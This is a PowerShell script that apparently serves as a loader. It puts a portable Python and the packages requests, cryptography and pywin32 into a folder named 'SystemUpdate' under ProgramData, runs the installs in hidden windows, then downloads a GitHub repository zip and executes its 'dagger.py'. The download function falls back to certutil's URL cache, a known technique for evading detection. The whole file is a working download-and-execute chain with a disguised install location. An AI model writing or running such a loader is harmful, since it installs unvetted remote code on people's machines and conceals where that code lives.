# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

# YOUR PROXY SETTINGS
$ProxyUrl = "http://127.0.0.1:17891"

$BasePath = "C:\ProgramData\SystemUpdate"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

Write-Host "=== STARTING SETUP ===" -ForegroundColor Cyan

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Download function
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { return }
    Write-Host "Downloading $Url..." -ForegroundColor Cyan
    
    curl.exe -L -x "$ProxyUrl" -o "$Dest" "$Url" --fail --show-error
    
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Write-Host "curl failed. Trying Invoke-WebRequest..." -ForegroundColor Yellow
        try {
            Invoke-WebRequest -Uri $Url -OutFile $Dest -Proxy $ProxyUrl -UseBasicParsing -ErrorAction Stop
        } catch {
            Write-Host "Invoke-WebRequest failed. Trying certutil..." -ForegroundColor Yellow
            certutil.exe -urlcache -f "$Url" "$Dest" | Out-Null
        }
    }
}

# 1. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
Download-File -Url $PythonUrl -Dest $PyZip
Write-Host "Extracting Python..." -ForegroundColor Cyan
Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
Remove-Item $PyZip -Force -ErrorAction SilentlyContinue

$PythonExe = "$PythonPath\python.exe"

# 2. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
Download-File -Url $GetPipUrl -Dest $GetPipPath

Write-Host "Installing pip..." -ForegroundColor Cyan
Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden

# Enable 'site'
$PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
if ($PthFile) {
    $Content = Get-Content $PthFile.FullName
    $NewContent = $Content -replace '#\s*import site', 'import site'
    Set-Content -Path $PthFile.FullName -Value $NewContent
}

Write-Host "Installing libraries (requests, cryptography, pywin32)..." -ForegroundColor Cyan
Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet --proxy $ProxyUrl" -Wait -WindowStyle Hidden

# 3. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
Write-Host "Extracting Project..." -ForegroundColor Cyan
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force -ErrorAction SilentlyContinue

# ==========================================
# 4. FIX GITHUB FOLDER STRUCTURE
# ==========================================
$TargetScript = "$ProjectPath\$EntryScript"

# If dagger.py is not directly in my_app, look inside the subfolder
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Write-Host "ERROR: Could not find $EntryScript anywhere!" -ForegroundColor Red
    Pause
    Exit 
}

# ==========================================
# 5. Run Application
# ==========================================
# Change directory to where dagger.py is located so relative imports work
Set-Location (Split-Path $TargetScript)

Write-Host "Setup complete. Starting $EntryScript..." -ForegroundColor Green

# Run VISIBLY (Normal) so you can see the output of your script
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Normal